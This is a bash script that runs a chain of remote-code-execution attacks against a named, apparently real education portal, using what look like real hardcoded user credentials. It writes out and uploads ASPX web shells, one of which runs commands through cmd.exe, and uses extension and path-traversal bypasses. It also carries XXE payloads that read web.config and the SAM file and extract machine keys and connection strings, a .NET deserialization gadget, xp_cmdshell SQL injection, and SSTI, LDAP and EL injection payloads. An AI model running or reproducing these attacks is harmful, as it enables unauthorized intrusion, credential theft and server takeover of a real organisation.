#!/bin/bash

BASE_URL="https://portal.cloudcampus24.com"
USERNAME="DHA570292@dcc"
PASSWORD="Byazid129"
COOKIE_FILE="auth_cookies.txt"
OUTPUT_FILE="rce_exploitation_results.txt"

echo "========================================" | tee "$OUTPUT_FILE"
echo "Remote Code Execution Attempts" | tee -a "$OUTPUT_FILE"
echo "Target: $BASE_URL" | tee -a "$OUTPUT_FILE"
echo "IIS 10.0 + ASP.NET 4.0.30319" | tee -a "$OUTPUT_FILE"
echo "Date: $(date)" | tee -a "$OUTPUT_FILE"
echo "========================================" | tee -a "$OUTPUT_FILE"

# Login
echo -e "\n[+] Logging in..." | tee -a "$OUTPUT_FILE"
LOGIN_RESPONSE=$(curl -s -c "$COOKIE_FILE" "${BASE_URL}/UserAuth/Login")
CSRF_TOKEN=$(echo "$LOGIN_RESPONSE" | grep -oP '__RequestVerificationToken" type="hidden" value="\K[^"]+' | head -1)

curl -s -b "$COOKIE_FILE" -c "$COOKIE_FILE" \
  -X POST "${BASE_URL}/UserAuth/Login" \
  -d "UserName=${USERNAME}&Password=${PASSWORD}&__RequestVerificationToken=${CSRF_TOKEN}" \
  > /dev/null

echo "[+] Authenticated" | tee -a "$OUTPUT_FILE"

# ============================================
# 1. ASPX SHELL UPLOAD ATTEMPTS
# ============================================
echo -e "\n[1] Attempting ASPX Web Shell Upload" | tee -a "$OUTPUT_FILE"
echo "=====================================" | tee -a "$OUTPUT_FILE"

# Create various ASPX shell payloads
cat > /tmp/shell.aspx << 'EOF'
<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<script runat="server">
void Page_Load(object sender, EventArgs e)
{
    Response.Write("<pre>");
    Response.Write(System.Security.Principal.WindowsIdentity.GetCurrent().Name);
    Response.Write("</pre>");
}
</script>
EOF

cat > /tmp/cmd.aspx << 'EOF'
<%@ Page Language="C#" %>
<%
string cmd = Request["cmd"];
if (cmd != null) {
    System.Diagnostics.Process p = new System.Diagnostics.Process();
    p.StartInfo.FileName = "cmd.exe";
    p.StartInfo.Arguments = "/c " + cmd;
    p.StartInfo.UseShellExecute = false;
    p.StartInfo.RedirectStandardOutput = true;
    p.Start();
    Response.Write("<pre>" + p.StandardOutput.ReadToEnd() + "</pre>");
}
%>
EOF

# Try various upload endpoints
upload_endpoints=(
    "/Upload"
    "/FileUpload"
    "/UserProfile/UploadPhoto"
    "/UserProfile/UploadDocument"
    "/Admin/Upload"
    "/Result/Import"
    "/api/upload"
)

for endpoint in "${upload_endpoints[@]}"; do
    echo "[*] Testing upload to: $endpoint" | tee -a "$OUTPUT_FILE"

    # Try direct ASPX upload
    RESPONSE=$(curl -s -b "$COOKIE_FILE" \
        -F "file=@/tmp/shell.aspx" \
        "${BASE_URL}${endpoint}")

    echo "Response: ${RESPONSE:0:200}" | tee -a "$OUTPUT_FILE"

    # Check if file path is returned
    UPLOAD_PATH=$(echo "$RESPONSE" | grep -oP '/uploads/[^"<>\s]+\.aspx' | head -1)

    if [ -n "$UPLOAD_PATH" ]; then
        echo "[!] *** ASPX UPLOADED! ***" | tee -a "$OUTPUT_FILE"
        echo "[!] Path: $UPLOAD_PATH" | tee -a "$OUTPUT_FILE"

        # Try to execute it
        EXEC_RESPONSE=$(curl -s "${BASE_URL}${UPLOAD_PATH}")
        echo "[*] Execution response: $EXEC_RESPONSE" | tee -a "$OUTPUT_FILE"

        if echo "$EXEC_RESPONSE" | grep -iE "IIS APPPOOL|NT AUTHORITY|SYSTEM"; then
            echo "[!] *** REMOTE CODE EXECUTION SUCCESSFUL! ***" | tee -a "$OUTPUT_FILE"
        fi
    fi

    # Try double extension bypass
    RESPONSE=$(curl -s -b "$COOKIE_FILE" \
        -F "file=@/tmp/shell.aspx;filename=image.jpg.aspx" \
        "${BASE_URL}${endpoint}")

    # Try null byte
    RESPONSE=$(curl -s -b "$COOKIE_FILE" \
        -F "file=@/tmp/shell.aspx;filename=shell.aspx%00.jpg" \
        "${BASE_URL}${endpoint}")
done

# ============================================
# 2. PATH TRAVERSAL FOR FILE WRITE
# ============================================
echo -e "\n[2] Path Traversal for File Write" | tee -a "$OUTPUT_FILE"
echo "==================================" | tee -a "$OUTPUT_FILE"

traversal_names=(
    "../../shell.aspx"
    "../../../shell.aspx"
    "..%2F..%2Fshell.aspx"
    "....//....//shell.aspx"
)

for name in "${traversal_names[@]}"; do
    echo "[*] Testing: $name" | tee -a "$OUTPUT_FILE"

    RESPONSE=$(curl -s -b "$COOKIE_FILE" \
        -F "file=@/tmp/shell.aspx;filename=${name}" \
        "${BASE_URL}/UserProfile/UploadPhoto")

    # Try to access the uploaded file
    ACCESS=$(curl -s -o /dev/null -w "%{http_code}" "${BASE_URL}/shell.aspx")

    if [ "$ACCESS" = "200" ]; then
        echo "[!] *** TRAVERSAL SUCCESSFUL! Shell accessible at /shell.aspx ***" | tee -a "$OUTPUT_FILE"
    fi
done

# ============================================
# 3. XXE FOR FILE READ AND RCE
# ============================================
echo -e "\n[3] XXE for File Read and Command Execution" | tee -a "$OUTPUT_FILE"
echo "============================================" | tee -a "$OUTPUT_FILE"

# XXE payload to read web.config
xxe_read='<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///C:/inetpub/wwwroot/web.config">]><root>&xxe;</root>'

# XXE payload to read password files
xxe_passwords='<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///C:/Windows/System32/config/SAM">]><root>&xxe;</root>'

xxe_endpoints=(
    "/api/import"
    "/Result/ImportXML"
    "/Admin/Import"
    "/UserProfile/Import"
)

for endpoint in "${xxe_endpoints[@]}"; do
    echo "[*] Testing XXE on: $endpoint" | tee -a "$OUTPUT_FILE"

    RESPONSE=$(curl -s -b "$COOKIE_FILE" \
        -X POST "${BASE_URL}${endpoint}" \
        -H "Content-Type: application/xml" \
        -d "$xxe_read")

    # Check for web.config content
    if echo "$RESPONSE" | grep -qi "connectionStrings\|machineKey"; then
        echo "[!] *** WEB.CONFIG LEAKED VIA XXE! ***" | tee -a "$OUTPUT_FILE"
        echo "$RESPONSE" | tee -a "$OUTPUT_FILE"

        # Extract machine key
        MACHINE_KEY=$(echo "$RESPONSE" | grep -oP 'validationKey="[^"]+"' | cut -d'"' -f2)
        DECRYPTION_KEY=$(echo "$RESPONSE" | grep -oP 'decryptionKey="[^"]+"' | cut -d'"' -f2)

        if [ -n "$MACHINE_KEY" ]; then
            echo "[!] *** MACHINE KEYS EXTRACTED! ***" | tee -a "$OUTPUT_FILE"
            echo "[!] Validation Key: $MACHINE_KEY" | tee -a "$OUTPUT_FILE"
            echo "[!] Decryption Key: $DECRYPTION_KEY" | tee -a "$OUTPUT_FILE"
            echo "$MACHINE_KEY" > "machine_key_validation.txt"
            echo "$DECRYPTION_KEY" > "machine_key_decryption.txt"
        fi

        # Extract connection string
        CONN_STR=$(echo "$RESPONSE" | grep -oP 'connectionString="[^"]+"' | cut -d'"' -f2)

        if [ -n "$CONN_STR" ]; then
            echo "[!] *** DATABASE CONNECTION STRING! ***" | tee -a "$OUTPUT_FILE"
            echo "$CONN_STR" | tee -a "$OUTPUT_FILE"
        fi
    fi
done

# ============================================
# 4. DESERIALIZATION ATTACKS
# ============================================
echo -e "\n[4] .NET Deserialization Attacks" | tee -a "$OUTPUT_FILE"
echo "=================================" | tee -a "$OUTPUT_FILE"

# Test for JSON.NET deserialization
json_payload='{"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework","MethodName":"Start","ObjectInstance":{"$type":"System.Diagnostics.Process, System","StartInfo":{"FileName":"cmd.exe","Arguments":"/c whoami"}}}'

deser_endpoints=(
    "/api/process"
    "/api/user"
    "/UserProfile/Update"
    "/Admin/ProcessData"
)

for endpoint in "${deser_endpoints[@]}"; do
    echo "[*] Testing deserialization on: $endpoint" | tee -a "$OUTPUT_FILE"

    RESPONSE=$(curl -s -b "$COOKIE_FILE" \
        -X POST "${BASE_URL}${endpoint}" \
        -H "Content-Type: application/json" \
        -d "$json_payload")

    if echo "$RESPONSE" | grep -iE "IIS APPPOOL|NT AUTHORITY|whoami"; then
        echo "[!] *** DESERIALIZATION RCE SUCCESSFUL! ***" | tee -a "$OUTPUT_FILE"
        echo "$RESPONSE" | tee -a "$OUTPUT_FILE"
    fi
done

# ============================================
# 5. SSTI (Server-Side Template Injection)
# ============================================
echo -e "\n[5] Server-Side Template Injection (Razor)" | tee -a "$OUTPUT_FILE"
echo "===========================================" | tee -a "$OUTPUT_FILE"

ssti_payloads=(
    "@(7*7)"
    "@{System.Diagnostics.Process.Start(\"calc.exe\");}"
    "@System.Security.Principal.WindowsIdentity.GetCurrent().Name"
)

for payload in "${ssti_payloads[@]}"; do
    echo "[*] Testing SSTI: ${payload:0:40}..." | tee -a "$OUTPUT_FILE"

    PROFILE_PAGE=$(curl -s -b "$COOKIE_FILE" "${BASE_URL}/UserProfile/ProfileFull?id=DHA570292@dcc")
    PROFILE_CSRF=$(echo "$PROFILE_PAGE" | grep -oP '__RequestVerificationToken.*?value="\K[^"]+' | head -1)

    RESPONSE=$(curl -s -b "$COOKIE_FILE" \
        -X POST "${BASE_URL}/UserProfile/Update" \
        -d "Name=${payload}&__RequestVerificationToken=${PROFILE_CSRF}")

    # Check if template was executed
    VERIFY=$(curl -s -b "$COOKIE_FILE" "${BASE_URL}/UserProfile/ProfileFull?id=DHA570292@dcc")

    if echo "$VERIFY" | grep -E "49|IIS APPPOOL|NT AUTHORITY"; then
        echo "[!] *** SSTI SUCCESSFUL! ***" | tee -a "$OUTPUT_FILE"
        echo "$VERIFY" | grep -E "49|IIS|NT" | tee -a "$OUTPUT_FILE"
    fi
done

# ============================================
# 6. SQL INJECTION TO xp_cmdshell
# ============================================
echo -e "\n[6] SQL Injection to Enable xp_cmdshell" | tee -a "$OUTPUT_FILE"
echo "========================================" | tee -a "$OUTPUT_FILE"

# Enable xp_cmdshell and execute commands
cmdshell_payloads=(
    "'; EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE; EXEC xp_cmdshell 'whoami'--"
    "'; EXEC xp_cmdshell 'whoami'--"
    "'; EXEC xp_cmdshell 'net user'--"
    "'; EXEC xp_cmdshell 'type C:\inetpub\wwwroot\web.config'--"
)

for payload in "${cmdshell_payloads[@]}"; do
    echo "[*] Testing: ${payload:0:60}..." | tee -a "$OUTPUT_FILE"

    test_id="DHA570292@dcc${payload}"
    RESPONSE=$(curl -s -b "$COOKIE_FILE" "${BASE_URL}/UserProfile/ProfileFull?id=${test_id}")

    # Look for command output
    if echo "$RESPONSE" | grep -iE "IIS APPPOOL|NT AUTHORITY|Administrator|connectionStrings"; then
        echo "[!] *** XP_CMDSHELL EXECUTED! ***" | tee -a "$OUTPUT_FILE"
        echo "$RESPONSE" | grep -iE "IIS|NT|Admin|connection" | head -20 | tee -a "$OUTPUT_FILE"
    fi
done

# ============================================
# 7. LDAP INJECTION FOR AUTHENTICATION BYPASS
# ============================================
echo -e "\n[7] LDAP Injection Authentication Bypass" | tee -a "$OUTPUT_FILE"
echo "=========================================" | tee -a "$OUTPUT_FILE"

ldap_payloads=(
    "admin@dcc)(&))"
    "admin@dcc)(|(password=*))"
    "*)(uid=*))(|(uid=*"
    "admin@dcc))(|(password=*"
)

for payload in "${ldap_payloads[@]}"; do
    echo "[*] Testing LDAP injection: ${payload}" | tee -a "$OUTPUT_FILE"

    FRESH_LOGIN=$(curl -s -c "ldap_cookies.txt" "${BASE_URL}/UserAuth/Login")
    LDAP_CSRF=$(echo "$FRESH_LOGIN" | grep -oP '__RequestVerificationToken" type="hidden" value="\K[^"]+' | head -1)

    LOGIN_RESULT=$(curl -s -L -b "ldap_cookies.txt" -c "ldap_cookies.txt" \
        -X POST "${BASE_URL}/UserAuth/Login" \
        -d "UserName=${payload}&Password=anything&__RequestVerificationToken=${LDAP_CSRF}")

    if echo "$LOGIN_RESULT" | grep -qi "dashboard\|welcome" && ! echo "$LOGIN_RESULT" | grep -qi "invalid"; then
        echo "[!] *** LDAP INJECTION SUCCESSFUL! ***" | tee -a "$OUTPUT_FILE"
        echo "[!] Bypassed authentication with: $payload" | tee -a "$OUTPUT_FILE"
    fi
done

# ============================================
# 8. EXPRESSION LANGUAGE INJECTION
# ============================================
echo -e "\n[8] Expression Language Injection" | tee -a "$OUTPUT_FILE"
echo "==================================" | tee -a "$OUTPUT_FILE"

el_payloads=(
    "\${7*7}"
    "\${System.getProperty('user.name')}"
    "#{\${7*7}}"
)

for payload in "${el_payloads[@]}"; do
    echo "[*] Testing EL injection: ${payload}" | tee -a "$OUTPUT_FILE"

    PROFILE_PAGE=$(curl -s -b "$COOKIE_FILE" "${BASE_URL}/UserProfile/ProfileFull?id=DHA570292@dcc")
    EL_CSRF=$(echo "$PROFILE_PAGE" | grep -oP '__RequestVerificationToken.*?value="\K[^"]+' | head -1)

    RESPONSE=$(curl -s -b "$COOKIE_FILE" \
        -X POST "${BASE_URL}/UserProfile/Update" \
        -d "Name=${payload}&__RequestVerificationToken=${EL_CSRF}")

    VERIFY=$(curl -s -b "$COOKIE_FILE" "${BASE_URL}/UserProfile/ProfileFull?id=DHA570292@dcc")

    if echo "$VERIFY" | grep -E "49"; then
        echo "[!] *** EL INJECTION SUCCESSFUL! ***" | tee -a "$OUTPUT_FILE"
    fi
done

echo -e "\n========================================" | tee -a "$OUTPUT_FILE"
echo "RCE Exploitation Complete" | tee -a "$OUTPUT_FILE"
echo "Results saved to: $OUTPUT_FILE" | tee -a "$OUTPUT_FILE"
echo "========================================" | tee -a "$OUTPUT_FILE"
